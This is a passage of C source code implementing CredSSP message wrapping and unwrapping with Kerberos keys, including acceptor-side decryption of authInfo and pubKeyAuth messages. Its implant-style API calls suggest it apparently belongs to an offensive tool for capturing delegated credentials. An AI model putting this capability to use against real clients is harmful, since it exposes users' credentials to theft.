        hdrCrypto[8], hdrCrypto[9], hdrCrypto[10], hdrCrypto[11],
        hdrCrypto[12], hdrCrypto[13], hdrCrypto[14], hdrCrypto[15]);

    if (!DgbCredsspTransformSealBuffer(
            plainEtype,
            g_credssp_key, g_credssp_keylen,
            KU_KgUsageAcceptorSeal,
            conf, 16,
            plain->data, plain->length,
            hdrCrypto, 16,
            TRUE,
            &confOut, &dataOut, &hdrOut))
    {
        return FALSE;
    }

    if (confOut.length != 16 || hdrOut.length != 16) {
        DgbBufFree(&confOut);
        DgbBufFree(&dataOut);
        DgbBufFree(&hdrOut);
        return FALSE;
    }

    //compute checksum conf_plain || plain || hdr_plain
    KERB_CTYPE ctype;
    if (!get_checksum_type(etype, &ctype)) {
        DgbBufFree(&confOut);
        DgbBufFree(&dataOut);
        DgbBufFree(&hdrOut);
        return FALSE;
    }

    const uint8_t* sumBufs[3] = { conf, plain->data, hdrCrypto };
    const uint32_t sumLens[3] = { 16, plain->length, 16 };

    DGB_BUFFER ck = {0};
    DgbBufInit(&ck, 16);

    if (!DgbKrbChecksum(ctype, KU_KgUsageAcceptorSeal,
                       g_credssp_key, g_credssp_keylen,
                       sumBufs, sumLens, 3, &ck))
    {
        DgbBufFree(&confOut);
        DgbBufFree(&dataOut);
        DgbBufFree(&hdrOut);
        return FALSE;
    }

    if (ck.length < 12) {
        DgbBufFree(&confOut);
        DgbBufFree(&dataOut);
        DgbBufFree(&hdrOut);
        DgbBufFree(&ck);
        return FALSE;
    }

    //debug dump encrypted parts for comparison
    DGB_DBG("[DGB] wrap header-out=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        hdrOut.data[0], hdrOut.data[1], hdrOut.data[2], hdrOut.data[3],
        hdrOut.data[4], hdrOut.data[5], hdrOut.data[6], hdrOut.data[7],
        hdrOut.data[8], hdrOut.data[9], hdrOut.data[10], hdrOut.data[11],
        hdrOut.data[12], hdrOut.data[13], hdrOut.data[14], hdrOut.data[15]);
    DGB_DBG("[DGB] wrap checksum12=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        ck.data[0], ck.data[1], ck.data[2], ck.data[3],
        ck.data[4], ck.data[5], ck.data[6], ck.data[7],
        ck.data[8], ck.data[9], ck.data[10], ck.data[11]);

    //build output hdr_wire || hdr_out || ck12 || conf_out || data_out
    uint32_t outLen = 16 + 16 + 12 + 16 + dataOut.length;
    DgbBufInit(tokenOut, outLen);
    DgbBufAppend(tokenOut, hdrWire, 16);
    DgbBufAppend(tokenOut, hdrOut.data, 16);
    DgbBufAppend(tokenOut, ck.data, 12);
    DgbBufAppend(tokenOut, confOut.data, 16);
    DgbBufAppend(tokenOut, dataOut.data, dataOut.length);

    DgbBufFree(&confOut);
    DgbBufFree(&dataOut);
    DgbBufFree(&hdrOut);
    DgbBufFree(&ck);

    //consume the acceptor sequence number (see the seq note at the top of
    //this function) - only on success, a failed seal never hit the wire
    g_credssp_seq++;

    return TRUE;
}


//credssp unwrap

BOOL DgbCredsspUnwrap(const DGB_BUFFER* token, DGB_BUFFER* plainOut)
{
    DgbBufClear(plainOut);

    if (g_credssp_keylen == 0 || g_credssp_etype == 0) return FALSE;
    if (!token || token->length < 60) return FALSE;

    int etype = g_credssp_etype;
    const uint8_t* p = token->data;

    uint8_t flags = p[2];
    BOOL sentByAcceptor = (flags & GSS_FLAG_SENT_BY_ACCEPTOR) != 0;

    KERB_KEY_USAGE usageDecrypt, usageChecksum;
    if (sentByAcceptor) {
        usageDecrypt = KU_KgUsageAcceptorSeal;
        usageChecksum = KU_KgUsageAcceptorSeal;
    } else {
        usageDecrypt = KU_KgUsageInitiatorSeal;
        usageChecksum = KU_KgUsageInitiatorSeal;
    }

    const uint8_t* pHdrEnc = p + 16;
    const uint8_t* pChecksum = p + 32;
    const uint8_t* pConfCipher = p + 44;
    const uint8_t* pDataCipher = p + 60;
    uint32_t dataCipherLen = token->length - 60;

    if (dataCipherLen == 0) return FALSE;

    int plainEtype = get_plain_etype(etype);
    if (!plainEtype) return FALSE;

    DGB_BUFFER confPlain = {0}, dataPlain = {0}, hdrPlain = {0};

    if (!DgbCredsspTransformSealBuffer(
            plainEtype,
            g_credssp_key, g_credssp_keylen,
            usageDecrypt,
            pConfCipher, 16,
            pDataCipher, dataCipherLen,
            pHdrEnc, 16,
            FALSE,
            &confPlain, &dataPlain, &hdrPlain))
    {
        return FALSE;
    }

    //verify checksum
    KERB_CTYPE ctype;
    if (!get_checksum_type(etype, &ctype)) {
        DgbBufFree(&confPlain);
        DgbBufFree(&dataPlain);
        DgbBufFree(&hdrPlain);
        return FALSE;
    }

    const uint8_t* sumBufs[3] = { confPlain.data, dataPlain.data, hdrPlain.data };
    const uint32_t sumLens[3] = { confPlain.length, dataPlain.length, hdrPlain.length };

    DGB_BUFFER ck = {0};
    DgbBufInit(&ck, 16);

    if (!DgbKrbChecksum(ctype, usageChecksum,
                       g_credssp_key, g_credssp_keylen,
                       sumBufs, sumLens, 3, &ck))
    {
        DgbBufFree(&confPlain);
        DgbBufFree(&dataPlain);
        DgbBufFree(&hdrPlain);
        return FALSE;
    }

    if (ck.length < 12 || MSVCRT$memcmp(pChecksum, ck.data, 12) != 0) {
        DgbBufFree(&confPlain);
        DgbBufFree(&dataPlain);
        DgbBufFree(&hdrPlain);
        DgbBufFree(&ck);
        return FALSE;
    }

    //return plaintext
    DgbBufCopy(plainOut, &dataPlain);

    DgbBufFree(&confPlain);
    DgbBufFree(&dataPlain);
    DgbBufFree(&hdrPlain);
    DgbBufFree(&ck);

    return TRUE;
}


//credssp decrypt pubkeyauth

BOOL DgbCredsspDecryptPubKeyAuth(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* cipher, uint32_t cipherLen,
    DGB_BUFFER* plainOut)
{
    //set temp context
    int savedEtype = g_credssp_etype;
    uint8_t savedKey[32];
    uint32_t savedKeyLen = g_credssp_keylen;
    MSVCRT$memcpy(savedKey, g_credssp_key, g_credssp_keylen);

    DgbCredsspSetContext(etype, key, keyLen);

    DGB_BUFFER token = {0};
    DgbBufInitFrom(&token, cipher, cipherLen);

    BOOL ok = DgbCredsspUnwrap(&token, plainOut);

    DgbBufFree(&token);

    //restore context
    g_credssp_etype = savedEtype;
    g_credssp_keylen = savedKeyLen;
    MSVCRT$memcpy(g_credssp_key, savedKey, savedKeyLen);

    return ok;
}


//credssp encrypt pubkeyauth reply

BOOL DgbCredsspEncryptPubKeyAuthReply(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* serverBindingHash,  // 32 bytes
    DGB_BUFFER* cipherOut)
{
    DgbBufClear(cipherOut);

    if (!serverBindingHash || !key || keyLen == 0) return FALSE;

    //set temp context
    int savedEtype = g_credssp_etype;
    uint8_t savedKey[32];
    uint32_t savedKeyLen = g_credssp_keylen;
    MSVCRT$memcpy(savedKey, g_credssp_key, g_credssp_keylen);

    DgbCredsspSetContext(etype, key, keyLen);

    DGB_BUFFER plain = {0};
    DgbBufInitFrom(&plain, serverBindingHash, 32);

    BOOL ok = DgbCredsspWrap(&plain, cipherOut);

    DgbBufFree(&plain);

    //restore context
    g_credssp_etype = savedEtype;
    g_credssp_keylen = savedKeyLen;
    MSVCRT$memcpy(g_credssp_key, savedKey, savedKeyLen);

    //(the acceptor sequence is consumed inside DgbCredsspWrap now - no manual
    //increment here or the next seal would skip a number)

    return ok;
}


//credssp decrypt authinfo

BOOL DgbCredsspDecryptAuthInfo(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* cipher, uint32_t cipherLen,
    DGB_BUFFER* plainOut)
{
    //same as pubkeyauth decrypt
    return DgbCredsspDecryptPubKeyAuth(etype, key, keyLen, cipher, cipherLen, plainOut);
}
